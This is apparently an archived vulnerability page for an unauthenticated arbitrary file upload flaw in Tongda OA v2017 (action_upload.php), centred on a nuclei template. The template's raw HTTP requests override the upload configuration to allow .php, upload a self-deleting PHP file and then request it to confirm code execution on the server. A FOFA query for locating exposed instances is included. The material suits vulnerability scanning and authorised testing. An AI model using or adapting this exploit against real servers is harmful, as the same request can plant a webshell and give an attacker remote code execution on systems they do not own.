---
title: 'tongda-action-uploadfile: Tongda OA v2017 action_upload - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA v2017
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-action-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/2e3Pzw0i3t97zQW9VC_3fcsdcTUBt5uTs98Wh0_uVheQVQgP52SRLXBmzZKfP02TjbT9tF3i3s2dN2RzeWFoURm-64-WrX_SQPeML1xcms1RhLE9-snM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-action-uploadfile.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2017-action_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1265261.html
- https://vuls.vercel.app/PeiQi/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://cloud.tencent.com/developer/article/1856837
- https://developer.aliyun.com/article/1214328
- https://github.com/Fu5r0dah/TongdaScan_go
---

# tongda-action-uploadfile: Tongda OA v2017 action_upload - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2e3Pzw0i3t97zQW9VC_3fcsdcTUBt5uTs98Wh0_uVheQVQgP52SRLXBmzZKfP02TjbT9tF3i3s2dN2RzeWFoURm-64-WrX_SQPeML1xcms1RhLE9-snM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA v2017
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda OA v2017 action_upload.php file filtering is insufficient and does not require background permissions, resulting in arbitrary file upload vulnerabilities

## PoC

```yaml
id: tongda-action-uploadfile

info:
  name: Tongda OA v2017 action_upload - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Tongda OA v2017 action_upload.php file filtering is insufficient and does not require background permissions, resulting in arbitrary file upload vulnerabilities
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
    - https://github.com/shadow1ng/fscan/blob/main/WebScan/pocs/tongda-v2017-uploadfile.yml
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere_2017:*:*:*:*:*:*:*:*
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    vendor: tongda2000
    product: office_anywhere_2017
    fofa-query: app="TDXK-通达OA"
  tags: tongda,fileupload,intrusive,router,vuln
variables:
  string: "tongda-action-uploadfile"

http:
  - raw:
      - |
        POST /module/ueditor/php/action_upload.php?action=uploadfile HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjhddzlqp

        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="CONFIG[fileFieldName]"

        ffff
        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="CONFIG[fileMaxSize]"

        1000000000
        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="CONFIG[filePathFormat]"

        {{randstr}}
        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="CONFIG[fileAllowFiles][]"

        .php
        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="ffff"; filename="test.php"
        Content-Type: application/octet-stream

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        ------WebKitFormBoundaryjhddzlqp
        Content-Disposition: form-data; name="mufile"

        submit
        ------WebKitFormBoundaryjhddzlqp--
      - |
        GET {{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008a7c57291e30e6e167d8ddf59ef512af6f643c5d60b64ed6e6804775e5a38a70022100818802e6909f6111563707227517c585c5fb800e1103930d71012b10e5b61945:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-action-uploadfile-tongda-oa-v2017-action-upload-arbitrary-file-upload.yaml`](../../pocs/2025/2025_tongda-action-uploadfile-tongda-oa-v2017-action-upload-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-action-uploadfile.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2017-action_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1265261.html
- https://vuls.vercel.app/PeiQi/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://cloud.tencent.com/developer/article/1856837
- https://developer.aliyun.com/article/1214328
- https://github.com/Fu5r0dah/TongdaScan_go
